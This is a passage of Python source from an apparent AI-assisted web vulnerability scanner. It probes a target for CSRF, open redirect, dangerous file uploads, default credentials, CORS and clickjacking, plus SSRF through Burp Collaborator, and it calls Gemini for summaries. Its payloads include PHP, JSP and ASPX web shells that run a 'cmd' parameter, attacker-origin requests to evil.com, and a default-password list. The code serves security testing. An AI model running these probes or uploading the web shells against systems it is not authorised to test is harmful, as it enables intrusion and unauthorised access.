        self._emit(f"[CSRF] Cross-origin {method} {path} without CSRF token", "test", self.PHASE_TEST)

        # Send request without Origin / Referer (simulates cross-site POST)
        anon = self._make_session()
        r = self._req(anon, method, path,
                      headers={"Content-Type": "application/x-www-form-urlencoded",
                               "Origin": "https://evil.com",
                               "Referer": "https://evil.com/attack.html"},
                      data={"action": "test", "submit": "1"})
        if r is None:
            return

        if r.status_code in (200, 201, 202, 204):
            # Look for CSRF token absence signals
            body = self._body_of(r, 300)
            has_token = any(t in body.lower() for t in
                           ["csrf", "_token", "authenticity_token", "xsrf"])
            if not has_token:
                self._add_finding(
                    f"CSRF — State-changing endpoint missing CSRF protection",
                    "MEDIUM",
                    f"{method} {path}",
                    f"Cross-origin POST returned HTTP {r.status_code}.\n"
                    f"Origin: evil.com | No CSRF token in response.\nBody: {body[:200]}",
                    f"The endpoint {path} accepted a {method} request from an external origin "
                    f"(evil.com) and returned success without requiring a CSRF token. "
                    f"This allows cross-site request forgery attacks.",
                    "CWE-352"
                )

    # ------------------------------------------------------------------ Open Redirect
    def _test_open_redirect(self, session, ep: dict):
        """Test redirect/url/return params for unvalidated external redirect."""
        path   = ep.get("path", "/")
        params = ep.get("params", [])
        redirect_params = ["redirect", "redirect_uri", "redirect_url", "return",
                           "return_url", "returnto", "next", "continue", "url",
                           "goto", "dest", "destination", "target", "redir",
                           "callback", "forward", "location", "out"]
        evil_url = "https://evil.example.com/phishing"

        for param in params:
            if param.lower() in redirect_params:
                self._emit(f"[OpenRedirect] Testing ?{param}= on {path}", "test", self.PHASE_TEST)
                # Don't follow redirect — inspect Location header directly
                r = self._req(session, "GET", path,
                              params={param: evil_url},
                              allow_redirects=False)
                if r is None:
                    continue
                loc = r.headers.get("Location", "")
                if r.status_code in (301, 302, 303, 307, 308) and "evil.example.com" in loc:
                    self._add_finding(
                        f"Open Redirect via ?{param}=",
                        "MEDIUM",
                        f"GET {path}?{param}=<evil_url>",
                        f"HTTP {r.status_code} Location: {loc}",
                        f"The parameter '{param}' redirected to an external attacker-controlled domain "
                        f"without validation. Can be used for phishing.",
                        "CWE-601"
                    )

    # ------------------------------------------------------------------ File Upload
    def _test_file_upload(self, session, ep: dict):
        """Test file upload forms for dangerous extension acceptance."""
        forms = ep.get("forms", [])
        for form in forms:
            if not form.get("has_file"):
                continue
            action = form.get("action", self._base_url + ep.get("path", "/"))
            method = form.get("method", "POST")
            self._emit(f"[Upload] Testing file upload on {action}", "test", self.PHASE_TEST)

            test_files = [
                ("shell.php",   b"<?php system($_GET['cmd']); ?>", "application/octet-stream"),
                ("shell.php.jpg", b"<?php system($_GET['cmd']); ?>", "image/jpeg"),
                ("shell.jsp",   b'<% Runtime.getRuntime().exec(request.getParameter("cmd")); %>', "application/octet-stream"),
                ("shell.aspx",  b'<% Response.Write(System.Diagnostics.Process.Start("cmd.exe","/c "+Request["cmd"])); %>', "application/octet-stream"),
                ("eicar.txt",   b"X5O!P%@AP[4\\PZX54(P^)7CC)7}$EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*", "text/plain"),
            ]

            for fname, fcontent, ftype in test_files:
                try:
                    fields = {k: (None, v) for k, v in form.get("fields", {}).items()
                              if v != "__file__"}
                    for k in form.get("fields", {}):
                        if form["fields"][k] == "__file__":
                            fields[k] = (fname, fcontent, ftype)
                    r = self._req(session, method, action, files=fields)
                    if r and r.status_code in (200, 201):
                        body = self._body_of(r, 300)
                        # Check if filename is reflected (indicates stored)
                        if fname in body or fname.split(".")[0] in body:
                            self._add_finding(
                                f"Dangerous File Upload Accepted — {fname}",
                                "CRITICAL",
                                f"{method} {action}",
                                f"File: {fname} ({ftype})\nHTTP {r.status_code}: {body[:200]}",
                                f"The upload endpoint accepted a file with a dangerous extension "
                                f"({fname}). If stored and served, this could allow Remote Code Execution.",
                                "CWE-434"
                            )
                            break
                except Exception as e:
                    self._emit(f"[Upload] Error testing {fname}: {e}", "error", self.PHASE_TEST)

    # ------------------------------------------------------------------ Security Misconfiguration
    def _test_security_misconfig(self, session):
        """Check for exposed config files, backup files, default creds, verbose errors."""
        # Already covered by _test_info_disclosure for paths — here we add:

        # 1. Default credential probe on login endpoints
        default_creds = [
            ("admin", "admin"), ("admin", "password"), ("admin", "123456"),
            ("admin", "admin123"), ("root", "root"), ("administrator", "administrator"),
            ("test", "test"), ("guest", "guest"),
        ]
        for login_path in ["/login", "/admin/login", "/admin", "/signin", "/wp-login.php"]:
            r_check = self._req(session, "GET", login_path)
            if r_check is None or r_check.status_code not in (200,):
                continue
            self._emit(f"[Misconfig] Trying default creds on {login_path}", "test", self.PHASE_TEST)
            for user, pwd in default_creds[:6]:
                r = self._req(session, "POST", login_path,
                              data={"username": user, "password": pwd,
                                    "email": user, "user": user, "pass": pwd},
                              headers={"Content-Type": "application/x-www-form-urlencoded"})
                if r and r.status_code in (200, 302):
                    body = self._body_of(r, 300).lower()
                    # Signs of successful login: redirect away from login, or dashboard keywords
                    is_success = (r.status_code == 302 and "login" not in r.headers.get("Location","").lower()) or \
                                 any(k in body for k in ["dashboard","logout","welcome","profile","account"])
                    if is_success:
                        self._add_finding(
                            f"Default Credentials Work on {login_path}",
                            "CRITICAL",
                            f"POST {login_path}",
                            f"Username: {user} | Password: {pwd}\nHTTP {r.status_code}: {body[:150]}",
                            f"The login endpoint accepted default credentials ({user}/{pwd}). "
                            f"This allows trivial unauthorized access.",
                            "CWE-521"
                        )
                        break

        # 2. CORS misconfiguration check
        self._emit("[Misconfig] Checking CORS policy…", "test", self.PHASE_TEST)
        r_cors = self._req(session, "GET", "/api",
                           headers={"Origin": "https://evil.example.com"})
        if r_cors:
            acao = r_cors.headers.get("Access-Control-Allow-Origin", "")
            acac = r_cors.headers.get("Access-Control-Allow-Credentials", "")
            if acao == "*" and "true" in acac.lower():
                self._add_finding(
                    "CORS Wildcard + Allow-Credentials",
                    "HIGH",
                    "GET /api (CORS)",
                    f"Access-Control-Allow-Origin: {acao}\nAccess-Control-Allow-Credentials: {acac}",
                    "CORS is configured with a wildcard origin AND Allow-Credentials=true. "
                    "This allows any external site to make credentialed cross-origin requests.",
                    "CWE-942"
                )
            elif "evil.example.com" in acao:
                self._add_finding(
                    "CORS — Origin Reflection (Arbitrary Origin Trusted)",
                    "HIGH",
                    "GET /api (CORS)",
                    f"Sent Origin: evil.example.com\nAccess-Control-Allow-Origin: {acao}",
                    "The server reflects the attacker-supplied Origin header back as the allowed origin. "
                    "Combined with Allow-Credentials, this enables cross-origin data exfiltration.",
                    "CWE-942"
                )

        # 3. Clickjacking — missing X-Frame-Options
        self._emit("[Misconfig] Checking clickjacking headers…", "test", self.PHASE_TEST)
        r_root = self._req(session, "GET", "/")
        if r_root:
            xfo = r_root.headers.get("X-Frame-Options", "")
            csp = r_root.headers.get("Content-Security-Policy", "")
            if not xfo and "frame-ancestors" not in csp.lower():
                self._add_finding(
                    "Clickjacking — Missing X-Frame-Options",
                    "MEDIUM",
                    "GET /",
                    f"X-Frame-Options: (absent)\nCSP: {csp[:100] or '(absent)'}",
                    "No X-Frame-Options or CSP frame-ancestors directive. The site can be embedded "
                    "in an iframe by an attacker to perform clickjacking attacks.",
                    "CWE-1021"
                )
            # Security headers audit
            missing_headers = []
            for hdr in ["Strict-Transport-Security", "X-Content-Type-Options",
                        "Referrer-Policy", "Permissions-Policy"]:
                if hdr not in r_root.headers:
                    missing_headers.append(hdr)
            if len(missing_headers) >= 2:
                self._add_finding(
                    f"Missing Security Headers ({len(missing_headers)})",
                    "LOW",
                    "GET / (HTTP headers)",
                    f"Missing: {', '.join(missing_headers)}",
                    f"The following security response headers are absent: {', '.join(missing_headers)}. "
                    f"These headers reduce exposure to various client-side attacks.",
                    "CWE-693"
                )


    # ===================================================================
    # PHASE 4 — OOB VIA BURP COLLABORATOR (optional)
    # ===================================================================
    async def _burp_oob_ssrf(self, crawled_eps: list):
        """Try Burp Collaborator SSRF probes. Any error is silently skipped."""
        try:
            from mcp.client.sse import sse_client
            from mcp import ClientSession

            self._emit("[OOB] Connecting to Burp for Collaborator payload…", "info", self.PHASE_OOB)
            async with sse_client(self.burp_url + "/") as (read, write):
                async with ClientSession(read, write) as session:
                    await session.initialize()

                    res = await session.call_tool("generate_collaborator_payload", {})
                    if not (res and res.content):
                        self._emit("[OOB] Collaborator: no payload returned.", "warning", self.PHASE_OOB)
                        return
                    raw = res.content[0].text if hasattr(res.content[0], "text") else str(res.content[0])
                    payload_data = self._safe_json(raw, "collab_payload") or {}
                    collab_url = (payload_data.get("payload") or payload_data.get("url")
                                  or payload_data.get("collaboratorPayload") or raw.strip())
                    collab_id  = (payload_data.get("payloadId") or payload_data.get("id") or collab_url)
                    if not collab_url:
                        return
                    self._emit(f"[OOB] Collaborator payload: {collab_url}", "info", self.PHASE_OOB)

                    # Inject into discovered SSRF-prone params via Burp send_http1_request
                    ssrf_params = ["url", "redirect", "callback", "webhook", "next",
                                   "return_url", "dest", "uri", "fetch", "proxy", "image"]
                    injected = 0
                    for ep in crawled_eps[:30]:
                        for param in ep.get("params", []):
                            if param.lower() in ssrf_params and injected < 10:
                                path = ep.get("path", "/")
                                new_path = path + ("?" if "?" not in path else "&") + \
                                           f"{param}={urllib.parse.quote(collab_url, safe='')}"
                                raw_req = (f"GET {new_path} HTTP/1.1\r\nHost: {self._host}\r\n"
                                           f"User-Agent: ReconForge/1.0\r\nConnection: close\r\n\r\n")
                                try:
                                    await session.call_tool("send_http1_request", {
                                        "content": raw_req,
                                        "targetHostname": self._host,
                                        "targetPort": self._port,
                                        "usesHttps": self._use_https
                                    })
                                    injected += 1
                                    self._emit(f"[OOB] Injected Collaborator into {path}?{param}=", "test", self.PHASE_OOB)
                                except Exception:
                                    pass

                    # Poll for interactions
                    import asyncio as _a
                    await _a.sleep(6)
                    res2 = await session.call_tool("get_collaborator_interactions",
                                                   {"payloadId": collab_id})
                    if res2 and res2.content:
                        raw2 = res2.content[0].text if hasattr(res2.content[0], "text") else str(res2.content[0])
                        idata = self._safe_json(raw2, "collab_interactions")
                        interactions = (idata if isinstance(idata, list)
                                        else idata.get("interactions", []) if isinstance(idata, dict) else [])
                        if interactions:
                            self._add_finding(
                                "SSRF Confirmed via Burp Collaborator OOB",
                                "CRITICAL",
                                f"{self._host} (URL parameter injection)",
                                f"{len(interactions)} callback(s): {str(interactions[0])[:200]}",
                                f"Burp Collaborator received {len(interactions)} callback(s) after "
                                f"injecting the OOB payload into URL-like parameters. Confirmed SSRF.",
                                "CWE-918"
                            )
                        else:
                            self._emit("[OOB] No Collaborator interactions detected.", "info", self.PHASE_OOB)

        except Exception as e:
            self._emit(f"[OOB] Burp Collaborator unavailable: {e} — skipping OOB probes.", "warning", self.PHASE_OOB)

    # ===================================================================
    # PHASE 5 — FINAL AI REPORT
    # ===================================================================
    def _ai_triage_scanner_issues(self, scanner_issues: list):
        sev_map = {"high": "HIGH", "critical": "CRITICAL", "medium": "MEDIUM",
                   "low": "LOW", "info": "INFO"}
        for iss in scanner_issues[:15]:
            if not isinstance(iss, dict):
                continue
            name   = iss.get("issueName") or iss.get("name") or iss.get("type", "Unknown")
            sev    = sev_map.get(str(iss.get("severity", "low")).lower(), "LOW")
            url    = iss.get("url") or iss.get("path", "")
            detail = (iss.get("issueDetail") or iss.get("detail") or iss.get("description", ""))[:300]
            if sev in ("HIGH", "CRITICAL", "MEDIUM"):
                self._add_finding(f"Burp Scanner: {name}", sev, url, detail[:200],
                                  f"Burp Scanner detected: {name}. {detail}", "")

    def _ask_gemini(self, prompt: str, json_mode: bool = False) -> str:
        if not genai or not self.gemini_key:
            return ""
        try:
            cfg = types.GenerateContentConfig(temperature=0.2)
            if json_mode:
                cfg = types.GenerateContentConfig(response_mime_type="application/json", temperature=0.2)
            client = genai.Client(api_key=self.gemini_key)
            resp = client.models.generate_content(model=self.gemini_model, contents=prompt, config=cfg)
            return resp.text or ""
        except Exception as e:
            self._emit(f"Gemini call failed: {e}", "warning", self.PHASE_PLAN)
            return ""

    def _final_ai_summary(self) -> str:
        if not genai or not self.gemini_key or not self._findings:
            return ""
        findings_text = json.dumps(self._findings[:10], indent=2)
        prompt = (f"You are a senior penetration tester summarizing a security test of '{self._host}'.\n"
                  f"{len(self._findings)} finding(s) were discovered:\n{findings_text}\n\n"
                  f"Write a 3-5 sentence executive summary covering:\n"
                  f"1. The most critical risk\n2. Overall attack surface\n3. Highest-priority fix.\n"
                  f"Keep concise, no markdown headers.")
        return self._ask_gemini(prompt)

    # ===================================================================
    # MAIN ORCHESTRATOR
    # ===================================================================
    def run(self):
        """Entry point — called in a background thread."""

        async def _async_run():
            self._emit(f"\U0001f680 Starting AI Auto-Test for {self._host}", "info", self.PHASE_RECON)

            # ---- PHASE 1: INDEPENDENT RECON CRAWL -------------------------
            self.update_fn(self.run_id, list(self._log), list(self._findings), self.PHASE_RECON)
            self._emit(f"[Recon] Crawling {self._base_url} directly…", "info", self.PHASE_RECON)
            session = self._make_session()
            crawled_eps = self._crawl(session) if session else []
            self._emit(f"[Recon] Crawl complete: {len(crawled_eps)} endpoint(s) found.", "success", self.PHASE_RECON)

            # Optional: also pull from Burp (non-fatal)
            burp_eps, scanner_issues = await self._burp_passive_pull()
            self._ai_triage_scanner_issues(scanner_issues)

            # ---- PHASE 2: AI TEST PLANNING ---------------------------------
            self.update_fn(self.run_id, list(self._log), list(self._findings), self.PHASE_PLAN)
            self._emit("[Plan] Building test plan from crawler + Burp data…", "info", self.PHASE_PLAN)
            test_cases = self._plan_tests(crawled_eps, burp_eps, scanner_issues)

            # ---- PHASE 3: ACTIVE TESTS (direct HTTP) -----------------------
            self.update_fn(self.run_id, list(self._log), list(self._findings), self.PHASE_TEST)
            self._emit(f"[Test] Running {len(test_cases)} test case(s) + fixed probes…", "info", self.PHASE_TEST)

            # Always run fixed probes
            self._test_info_disclosure(session)
            self._test_session_management(session)
            self._test_security_misconfig(session)

            # Per-test-case runners
            for tc in test_cases:
                tc_type = tc.get("type", "AuthBypass")
                self._emit(
                    f"[Test] {tc.get('test_id','?')} | {tc_type} | {tc.get('method','GET')} {tc.get('path','/')}",
                    "test", self.PHASE_TEST
                )
                try:
                    if tc_type == "IDOR":
                        self._test_idor(session, tc)
                    elif tc_type in ("AuthBypass",):
                        self._test_auth_bypass(session, tc)
                    elif tc_type in ("BrokenAccessControl", "BOLA"):
                        self._test_broken_access_control(session, tc)
                    elif tc_type == "MassAssignment":
                        self._test_mass_assignment(session, tc)
                    elif tc_type == "SSRF":
                        self._test_ssrf_direct(session, tc)
                    elif tc_type == "SessionMgmt":
                        self._test_session_management(session)
                    elif tc_type == "XSS":
                        self._test_xss(session, tc)
                    elif tc_type == "SQLi":
                        self._test_sqli(session, tc)
                    elif tc_type == "CSRF":
                        self._test_csrf(session, tc)
                    elif tc_type == "OpenRedirect":
                        self._test_open_redirect(session, tc)
                    elif tc_type == "FileUpload":
                        self._test_file_upload(session, tc)
                    elif tc_type == "InfoDisclosure":
                        pass   # already done above
                    else:
                        self._emit(f"[Test] {tc_type} — no probe implemented yet.", "info", self.PHASE_TEST)
                except Exception as exc:
                    self._emit(f"[Test] Error in {tc_type}: {exc}", "error", self.PHASE_TEST)

            # ---- PHASE 4: OOB VIA BURP COLLABORATOR (optional) ------------
            self.update_fn(self.run_id, list(self._log), list(self._findings), self.PHASE_OOB)
            await self._burp_oob_ssrf(crawled_eps)

            # ---- PHASE 5: FINAL REPORT -------------------------------------
            self.update_fn(self.run_id, list(self._log), list(self._findings), self.PHASE_REPORT)
            self._emit(
                f"[Report] Testing complete. {len(self._findings)} finding(s) found.",
                "success", self.PHASE_REPORT
            )
            if self._findings:
                summary = self._final_ai_summary()
                if summary:
                    self._emit(f"[Report] AI Summary: {summary}", "info", self.PHASE_REPORT)
            else:
                self._emit(
                    "[Report] No confirmed issues found in automated probes — manual review recommended.",
                    "info", self.PHASE_REPORT
                )
            self.update_fn(self.run_id, list(self._log), list(self._findings),
                           self.PHASE_REPORT, status="done")

        try:
            asyncio.run(_async_run())
        except Exception as e:
            logger.exception("AutoTester fatal error")
            self.update_fn(self.run_id, list(self._log), list(self._findings),
                           self.PHASE_REPORT, status="error", error=str(e))



def summarize_js_findings_with_ai(domain: str, scripts_count: int, findings: Dict[str, Any], api_key: str = "", model_name: str = "gemini-3.1-flash-lite") -> str:
    """Uses Gemini to generate a concise, actionable security summary of JavaScript AST findings."""
    endpoints = findings.get("endpoints", [])
    sinks = findings.get("dom_sinks", [])
    secrets = findings.get("secrets", [])

    heuristic_summary = (
        f"Analyzed {scripts_count} JavaScript file(s) captured from Burp for '{domain}'. "
        f"Discovered {len(endpoints)} API route(s), {len(sinks)} DOM sink(s), and {len(secrets)} potential secret(s)."
    )

    if not api_key or not genai:
        return heuristic_summary

    prompt = f"""
You are an expert security engineer reviewing client-side JavaScript AST analysis findings for target '{domain}'.
Captured files: {scripts_count}

Findings summary:
- Hidden API endpoints: {len(endpoints)} routes (e.g. {[e.get('path') for e in endpoints[:5]]})
- DOM execution sinks (XSS risk): {len(sinks)} (e.g. {[s.get('sink') for s in sinks[:3]]})
- Exposed secrets/tokens: {len(secrets)} (e.g. {[sc.get('category') for sc in secrets[:3]]})

Write a sharp, 2-to-3 sentence executive security summary prioritizing what the tester should investigate first (e.g. specific routes or dangerous sinks). Do not use bullet points or markdown headers. Keep under 50 words.
"""

    try:
        client = genai.Client(api_key=api_key)
        resp = client.models.generate_content(
            model=model_name or "gemini-3.1-flash-lite",
            contents=prompt
        )
        if resp.text and len(resp.text.strip()) > 15:
            return resp.text.strip()
    except Exception as e:
        logger.warning(f"Gemini JS summary generation failed ({e}); using heuristic.")

    return heuristic_summary

